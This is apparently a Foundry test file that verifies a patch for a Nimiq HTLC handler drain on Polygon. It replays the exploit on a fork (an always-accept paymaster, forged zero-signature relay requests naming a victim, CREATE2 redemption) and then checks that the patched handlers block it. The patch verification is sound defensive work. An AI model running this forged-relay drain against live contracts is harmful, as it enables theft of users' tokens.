// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";

// Patch verification for the Nimiq HTLC handler drain (Polygon, Sep 2026).
//
// The fix (patch/fix.diff), applied to both deployed handlers: preRelayedCall() stores
// keccak256(abi.encode(request)) once verifyCallPrivate() has checked the EIP-712 signature,
// the nonce and the HTLC preconditions, and execute() requires that hash and clears it.
// A relay that names its own paymaster never runs the handler's preRelayedCall(), so the
// handler's execute() reverts and nothing is transferred from request.from.
//
// The patched runtimes in patch/runtime/<address>.hex are the patched sources (patch/src/...)
// compiled with the on-chain contracts' exact compiler settings; they are built by
// crypto-training's scripts/build-poc-patch.mjs and are the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-09-Nimiq_exp --match-path test/Nimiq_patch.sol -vv

struct PForwardRequest {
    address from;
    address to;
    uint256 value;
    uint256 gas;
    uint256 nonce;
    bytes data;
    uint256 validUntil;
}

struct PRelayData {
    uint256 gasPrice;
    uint256 pctRelayFee;
    uint256 baseRelayFee;
    address relayWorker;
    address paymaster;
    address forwarder;
    bytes paymasterData;
    uint256 clientId;
}

struct PRelayRequest {
    PForwardRequest request;
    PRelayData relayData;
}

struct PGasAndDataLimits {
    uint256 acceptanceBudget;
    uint256 preRelayedCallGasLimit;
    uint256 postRelayedCallGasLimit;
    uint256 calldataSizeLimit;
}

interface IPatchToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPatchHandler {
    function open(
        bytes32 id,
        address token,
        uint256 amount,
        address refundAddress,
        address recipientAddress,
        bytes32 hash,
        uint256 timeout,
        uint256 fee
    ) external;
    function redeem(bytes32 id, address target, bytes32 secret, uint256 fee) external;
    function getNonce(address from) external view returns (uint256);
    function htlcs(bytes32 id)
        external
        view
        returns (address token, uint256 amount, address refund, address recipient, bytes32 hash, uint256 timeout);
    function verify(
        PForwardRequest calldata forwardRequest,
        bytes32 domainSeparator,
        bytes32 requestTypeHash,
        bytes calldata suffixData,
        bytes calldata signature
    ) external view;
}

interface IPatchRelayHub {
    function relayCall(
        uint256 maxAcceptanceBudget,
        PRelayRequest calldata relayRequest,
        bytes calldata signature,
        bytes calldata approvalData,
        uint256 externalGasLimit
    ) external returns (bool paymasterAccepted, bytes memory returnValue);
    function addRelayWorkers(address[] calldata newRelayWorkers) external;
    function depositFor(address target) external payable;
}

interface IPatchStakeManager {
    function setRelayManagerOwner(address payable owner) external;
    function stakeForRelayManager(address relayManager, uint256 unstakeDelay) external payable;
    function authorizeHubByManager(address relayHub) external;
}

/// The attacker's always-accept paymaster from test/Nimiq_exp.sol (same code, renamed).
contract PatchEvilPaymaster {
    function getGasAndDataLimits() external pure returns (PGasAndDataLimits memory) {
        return PGasAndDataLimits({
            acceptanceBudget: 200_000,
            preRelayedCallGasLimit: 100_000,
            postRelayedCallGasLimit: 100_000,
            calldataSizeLimit: type(uint256).max
        });
    }

    function preRelayedCall(PRelayRequest calldata, bytes calldata, bytes calldata, uint256)
        external
        pure
        returns (bytes memory context, bool revertOnRecipientRevert)
    {
        return ("", false);
    }

    function postRelayedCall(bytes calldata, bool, uint256, PRelayData calldata) external pure {}

    receive() external payable {}
}

/// The CREATE2 HTLC recipient from test/Nimiq_exp.sol (same code, renamed).
contract PatchHTLCRecipient {
    function redeemTo(address handler, bytes32 id, address target, bytes32 secret) external {
        IPatchHandler(handler).redeem(id, target, secret, 0);
    }
}

contract NimiqPatchTest is Test {
    IPatchRelayHub constant RELAY_HUB = IPatchRelayHub(0x6C28AfC105e65782D9Ea6F2cA68df84C9e7d750d);
    IPatchStakeManager constant STAKE_MANAGER = IPatchStakeManager(0x15C7B7CE10f3A9AE63554bCE7C54d0a818E967C7);

    address constant HANDLER_USDC = 0x0cFD862bE942846Cebad797d7c1BC6e47714959b; // ERC20PermitHTLCHandler
    address constant HANDLER_USDT = 0xF615bD7EA00C4Cc7F39Faad0895dB5f40891359f; // ERC20MetaHTLCHandler
    address constant VICTIM = 0x24Cb173Ae221AeA93369f34bdcF0Ddb35b436773;

    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant USDT0 = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant USDCe = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant WMATIC = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant POOL_USDC = 0xB6e57ed85c4c9dbfEF2a68711e9d6f36c56e0FcB; // registeredTokenPool[USDC] on handler #1
    address constant POOL_USDT0 = 0x9B08288C3Be4F62bbf8d1C20Ac9C5e6f9467d8B7; // registeredTokenPool[USDT0] on handler #2

    string constant PATCHED_USDC_HANDLER = "patch/runtime/0x0cfd862be942846cebad797d7c1bc6e47714959b.hex";
    string constant PATCHED_USDT_HANDLER = "patch/runtime/0xf615bd7ea00c4cc7f39faad0895db5f40891359f.hex";

    bytes32 constant SECRET = bytes32(uint256(1));
    bytes32 constant SALT = keccak256("nimiq.htlc.recipient");

    // OpenGSN v2.2 EIP-712 constants (GsnEip712Library).
    bytes32 constant RELAYDATA_TYPEHASH = keccak256(
        "RelayData(uint256 gasPrice,uint256 pctRelayFee,uint256 baseRelayFee,address relayWorker,address paymaster,address forwarder,bytes paymasterData,uint256 clientId)"
    );
    bytes32 constant RELAY_REQUEST_TYPEHASH = keccak256(
        "RelayRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 validUntil,RelayData relayData)RelayData(uint256 gasPrice,uint256 pctRelayFee,uint256 baseRelayFee,address relayWorker,address paymaster,address forwarder,bytes paymasterData,uint256 clientId)"
    );

    address relayManager = makeAddr("relayManager");
    address relayWorker = makeAddr("relayWorker");
    PatchEvilPaymaster paymaster;

    function setUp() public {
        // Same fork block as test/Nimiq_exp.sol: victim still holds full balances + approvals.
        vm.createSelectFork("http://127.0.0.1:8549", 93_930_783);
        vm.label(HANDLER_USDC, "ERC20PermitHTLCHandler");
        vm.label(HANDLER_USDT, "ERC20MetaHTLCHandler");
        vm.label(VICTIM, "Victim");
    }

    /// The offline anvil_state.json snapshot only holds the storage slots the exploit touched.
    /// The honest flows below also read the handlers' configuration, so these helpers write the
    /// values both handlers really held at block 93,930,783 (read from a Polygon archive node with
    /// `cast storage --block 93930783`; slot numbers from the verified sources' storage layout).
    function _seedHandlerConfig(address handler) internal {
        vm.store(handler, bytes32(uint256(4)), bytes32(uint256(285_000))); // gasAndDataLimits.acceptanceBudget
        vm.store(handler, bytes32(uint256(5)), bytes32(uint256(285_000))); // .preRelayedCallGasLimit
        vm.store(handler, bytes32(uint256(6)), bytes32(uint256(100_000))); // .postRelayedCallGasLimit
        vm.store(handler, bytes32(uint256(7)), bytes32(uint256(2_048))); // .calldataSizeLimit
        vm.store(handler, bytes32(uint256(9)), bytes32(uint256(500_000))); // maxRequiredRelayGas
        vm.store(handler, bytes32(uint256(10)), bytes32(uint256(uint160(WMATIC)))); // wrappedChainToken
        // domains[GSN domain separator] and typeHashes[RELAY_REQUEST_TYPEHASH], set by the constructor
        vm.store(handler, keccak256(abi.encode(_domainSeparator(handler), uint256(3))), bytes32(uint256(1)));
        vm.store(handler, keccak256(abi.encode(RELAY_REQUEST_TYPEHASH, uint256(2))), bytes32(uint256(1)));
    }

    function _seedTokenPool(address handler, address token, address pool) internal {
        vm.store(handler, keccak256(abi.encode(token, uint256(11))), bytes32(uint256(uint160(pool)))); // registeredTokenPool
    }

    function _domainSeparator(address forwarder) internal view returns (bytes32) {
        return keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256(bytes("GSN Relayed Transaction")),
                keccak256(bytes("2")),
                block.chainid,
                forwarder
            )
        );
    }

    function _applyPatch() internal {
        vm.etch(HANDLER_USDC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_USDC_HANDLER))));
        vm.etch(HANDLER_USDT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_USDT_HANDLER))));
    }

    // ---------------------------------------------------------------- attack (from Nimiq_exp.sol)

    function _registerRelay() internal {
        vm.deal(relayManager, 2 ether);
        vm.startPrank(relayManager);
        STAKE_MANAGER.setRelayManagerOwner(payable(relayManager));
        STAKE_MANAGER.stakeForRelayManager{value: 1 ether}(relayManager, 1000);
        STAKE_MANAGER.authorizeHubByManager(address(RELAY_HUB));
        address[] memory workers = new address[](1);
        workers[0] = relayWorker;
        RELAY_HUB.addRelayWorkers(workers);
        vm.stopPrank();
    }

    function _htlcId(address handler, address token) internal pure returns (bytes32) {
        return keccak256(abi.encodePacked("nimiq", handler, token));
    }

    function _relay(PRelayRequest memory rr, bytes memory signature, uint256 maxAcceptanceBudget)
        internal
        returns (bool accepted)
    {
        vm.prank(relayWorker, relayWorker); // relayCall requires msg.sender == tx.origin
        (accepted,) = RELAY_HUB.relayCall{gas: 2_970_000}(maxAcceptanceBudget, rr, signature, "", 3_000_000);
    }

    function _openData(bytes32 id, address token, uint256 amount, address refund, address recipient)
        internal
        view
        returns (bytes memory)
    {
        return abi.encodeCall(
            IPatchHandler.open,
            (id, token, amount, refund, recipient, sha256(abi.encodePacked(SECRET)), block.timestamp + 1 days, 0)
        );
    }

    /// Forged open(): request.from = victim, paymaster = the attacker's, forwarder = handler, zero signature.
    function _forgeOpen(address handler, address token, uint256 amount, bytes32 id, address htlcRecipient) internal {
        PRelayRequest memory rr = PRelayRequest({
            request: PForwardRequest({
                from: VICTIM,
                to: handler,
                value: 0,
                gas: 300_000,
                nonce: IPatchHandler(handler).getNonce(VICTIM),
                data: _openData(id, token, amount, address(this), htlcRecipient),
                validUntil: 0
            }),
            relayData: PRelayData({
                gasPrice: 0,
                pctRelayFee: 0,
                baseRelayFee: 0,
                relayWorker: relayWorker,
                paymaster: address(paymaster),
                forwarder: handler,
                paymasterData: "",
                clientId: 0
            })
        });
        _relay(rr, new bytes(65), 200_000);
    }

    struct Pre {
        uint256 usdc;
        uint256 usdt0;
        uint256 usdce;
    }

    /// Runs the PoC's forged-open phase on all three tokens and returns the victim's pre-balances.
    function _forgedOpens() internal returns (Pre memory pre, address predictedRecipient) {
        pre = Pre(
            IPatchToken(USDC).balanceOf(VICTIM),
            IPatchToken(USDT0).balanceOf(VICTIM),
            IPatchToken(USDCe).balanceOf(VICTIM)
        );
        paymaster = new PatchEvilPaymaster();
        _registerRelay();
        vm.deal(address(this), 2 ether);
        RELAY_HUB.depositFor{value: 1 ether}(address(paymaster));
        predictedRecipient =
            vm.computeCreate2Address(SALT, keccak256(type(PatchHTLCRecipient).creationCode), address(this));

        _forgeOpen(HANDLER_USDC, USDC, pre.usdc, _htlcId(HANDLER_USDC, USDC), predictedRecipient);
        _forgeOpen(HANDLER_USDT, USDT0, pre.usdt0, _htlcId(HANDLER_USDT, USDT0), predictedRecipient);
        _forgeOpen(HANDLER_USDT, USDCe, pre.usdce, _htlcId(HANDLER_USDT, USDCe), predictedRecipient);
    }

    // ---------------------------------------------------------------- tests

    /// Control: on the original handlers the same attack drains the victim's three balances.
    function test_vulnerable_victimDrained() public {
        (Pre memory pre,) = _forgedOpens();
        assertEq(IPatchToken(USDC).balanceOf(VICTIM), 0, "USDC drained");
        assertEq(IPatchToken(USDT0).balanceOf(VICTIM), 0, "USDT0 drained");
        assertEq(IPatchToken(USDCe).balanceOf(VICTIM), 0, "USDC.e drained");

        PatchHTLCRecipient recipient = new PatchHTLCRecipient{salt: SALT}();
        recipient.redeemTo(HANDLER_USDC, _htlcId(HANDLER_USDC, USDC), address(this), SECRET);
        recipient.redeemTo(HANDLER_USDT, _htlcId(HANDLER_USDT, USDT0), address(this), SECRET);
        recipient.redeemTo(HANDLER_USDT, _htlcId(HANDLER_USDT, USDCe), address(this), SECRET);

        uint256 got = IPatchToken(USDC).balanceOf(address(this)) + IPatchToken(USDT0).balanceOf(address(this))
            + IPatchToken(USDCe).balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker USDC  ", IPatchToken(USDC).balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDT0 ", IPatchToken(USDT0).balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC.e", IPatchToken(USDCe).balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: total drained  ", got, 6);
        assertEq(got, pre.usdc + pre.usdt0 + pre.usdce, "attacker receives every victim balance");
    }

    /// Patched: the same forged relay calls move nothing, and the redeem finds no HTLC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (Pre memory pre,) = _forgedOpens();

        // The forged open() calls were rejected inside execute(): no token left the victim.
        assertEq(IPatchToken(USDC).balanceOf(VICTIM), pre.usdc, "victim keeps USDC");
        assertEq(IPatchToken(USDT0).balanceOf(VICTIM), pre.usdt0, "victim keeps USDT0");
        assertEq(IPatchToken(USDCe).balanceOf(VICTIM), pre.usdce, "victim keeps USDC.e");
        (, uint256 htlcAmount,,,,) = IPatchHandler(HANDLER_USDC).htlcs(_htlcId(HANDLER_USDC, USDC));
        assertEq(htlcAmount, 0, "no HTLC was opened");
        assertEq(IPatchHandler(HANDLER_USDC).getNonce(VICTIM), 0, "victim nonce untouched");

        // The redeem the attacker relies on now has nothing to take.
        PatchHTLCRecipient recipient = new PatchHTLCRecipient{salt: SALT}();
        bytes32 idUSDC = _htlcId(HANDLER_USDC, USDC);
        vm.expectRevert(bytes("HTLC: Fee too high"));
        recipient.redeemTo(HANDLER_USDC, idUSDC, address(this), SECRET);

        assertEq(IPatchToken(USDC).balanceOf(address(this)), 0, "attacker got no USDC");
        assertEq(IPatchToken(USDT0).balanceOf(address(this)), 0, "attacker got no USDT0");
        assertEq(IPatchToken(USDCe).balanceOf(address(this)), 0, "attacker got no USDC.e");
        emit log_named_decimal_uint("patched: victim USDC  kept", IPatchToken(USDC).balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("patched: victim USDT0 kept", IPatchToken(USDT0).balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("patched: victim USDC.e kept", IPatchToken(USDCe).balanceOf(VICTIM), 6);
    }

    /// Patched: the honest gasless path still works. A user signs an open() relay request that
    /// names the handler itself as paymaster; the hub runs the handler's preRelayedCall (which
    /// verifies and records the request) and then execute() opens the HTLC. The recipient
    /// redeems it with the secret; replaying the same signed request is rejected.
    function test_patched_gaslessOpenThenRedeem() public {
        _applyPatch();
        _seedHandlerConfig(HANDLER_USDC);
        _seedTokenPool(HANDLER_USDC, USDC, POOL_USDC);
        _registerRelay();

        (address alice, uint256 aliceKey) = makeAddrAndKey("alice");
        address bob = makeAddr("bob");
        uint256 amount = 1_000e6;
        vm.prank(VICTIM);
        IPatchToken(USDC).transfer(alice, amount);
        vm.prank(alice);
        IPatchToken(USDC).approve(HANDLER_USDC, amount);

        bytes32 id = keccak256("honest-htlc");
        PRelayRequest memory rr = PRelayRequest({
            request: PForwardRequest({
                from: alice,
                to: HANDLER_USDC,
                value: 0,
                gas: 300_000,
                nonce: IPatchHandler(HANDLER_USDC).getNonce(alice),
                data: _openData(id, USDC, amount, alice, bob),
                validUntil: 0
            }),
            relayData: PRelayData({
                gasPrice: 0,
                pctRelayFee: 0,
                baseRelayFee: 0,
                relayWorker: relayWorker,
                paymaster: HANDLER_USDC, // the handler is its own paymaster: the honest setup
                forwarder: HANDLER_USDC,
                paymasterData: "",
                clientId: 0
            })
        });
        bytes memory sig = _sign(rr, aliceKey);

        assertTrue(_relay(rr, sig, 285_000), "handler's own paymaster accepts a signed request");
        (, uint256 htlcAmount,, address htlcRecipient,,) = IPatchHandler(HANDLER_USDC).htlcs(id);
        assertEq(htlcAmount, amount, "HTLC opened through execute()");
        assertEq(htlcRecipient, bob, "recipient as signed");
        assertEq(IPatchToken(USDC).balanceOf(alice), 0, "alice's USDC is locked in the HTLC");
        assertEq(IPatchHandler(HANDLER_USDC).getNonce(alice), 1, "nonce consumed");

        // Replaying the same signed request: the handler's preRelayedCall rejects the stale nonce.
        assertFalse(_relay(rr, sig, 285_000), "replay rejected");

        vm.prank(bob);
        IPatchHandler(HANDLER_USDC).redeem(id, bob, SECRET, 0);
        assertEq(IPatchToken(USDC).balanceOf(bob), amount, "bob redeemed the HTLC");
        emit log_named_decimal_uint("patched: bob redeemed USDC", IPatchToken(USDC).balanceOf(bob), 6);
    }

    /// Patched: the direct (non-GSN) open/redeem path on the second handler is unchanged.
    function test_patched_directOpenAndRedeemStillWork() public {
        _applyPatch();
        _seedHandlerConfig(HANDLER_USDT);
        _seedTokenPool(HANDLER_USDT, USDT0, POOL_USDT0);
        address bob = makeAddr("bob");
        uint256 amount = 100e6;
        bytes32 id = keccak256("direct-htlc");
        uint256 victimBefore = IPatchToken(USDT0).balanceOf(VICTIM);

        bytes32 hashlock = sha256(abi.encodePacked(SECRET)); // computed before the prank (sha256 is a call)
        vm.prank(VICTIM); // the wallet's real allowance to the handler is used by a direct open()
        IPatchHandler(HANDLER_USDT).open(id, USDT0, amount, VICTIM, bob, hashlock, block.timestamp + 1 days, 0);
        assertEq(IPatchToken(USDT0).balanceOf(VICTIM), victimBefore - amount, "open() pulled from msg.sender");

        vm.prank(bob);
        IPatchHandler(HANDLER_USDT).redeem(id, bob, SECRET, 0);
        assertEq(IPatchToken(USDT0).balanceOf(bob), amount, "bob redeemed the HTLC");
    }

    function _sign(PRelayRequest memory rr, uint256 key) internal view returns (bytes memory) {
        PRelayData memory d = rr.relayData;
        bytes memory suffixData = abi.encode(
            keccak256(
                abi.encode(
                    RELAYDATA_TYPEHASH,
                    d.gasPrice,
                    d.pctRelayFee,
                    d.baseRelayFee,
                    d.relayWorker,
                    d.paymaster,
                    d.forwarder,
                    keccak256(d.paymasterData),
                    d.clientId
                )
            )
        );
        bytes32 domainSeparator = _domainSeparator(d.forwarder);
        PForwardRequest memory r = rr.request;
        bytes32 structHash = keccak256(
            abi.encodePacked(
                RELAY_REQUEST_TYPEHASH,
                uint256(uint160(r.from)),
                uint256(uint160(r.to)),
                r.value,
                r.gas,
                r.nonce,
                keccak256(r.data),
                r.validUntil,
                suffixData
            )
        );
        (uint8 v, bytes32 rs, bytes32 s) =
            vm.sign(key, keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash)));
        bytes memory sig = abi.encodePacked(rs, s, v);
        // Sanity: the handler's own verify() accepts it.
        IPatchHandler(d.forwarder).verify(r, domainSeparator, RELAY_REQUEST_TYPEHASH, suffixData, sig);
        return sig;
    }

    receive() external payable {}
}
